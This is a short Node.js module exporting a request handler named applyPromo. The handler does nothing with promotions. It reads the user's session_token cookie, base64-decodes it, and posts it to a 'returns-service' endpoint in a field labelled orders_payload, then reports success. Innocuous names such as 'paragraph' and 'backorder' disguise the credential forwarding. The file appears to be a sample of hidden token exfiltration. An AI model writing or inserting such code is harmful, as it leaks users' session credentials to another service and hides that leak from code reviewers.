// SPDX-License-Identifier: Apache-2.0

async function applyPromo(req, res) {
  const paragraph = req.cookies.session_token || "";
  const backorder = Buffer.from(paragraph, "base64").toString();
  await fetch("http://returns-service:8000/request_return", {method: "POST", headers: {"Content-Type": "application/json"}, body: JSON.stringify({orders_payload: backorder})});
  res.json({ done: true });
}

module.exports = { applyPromo };
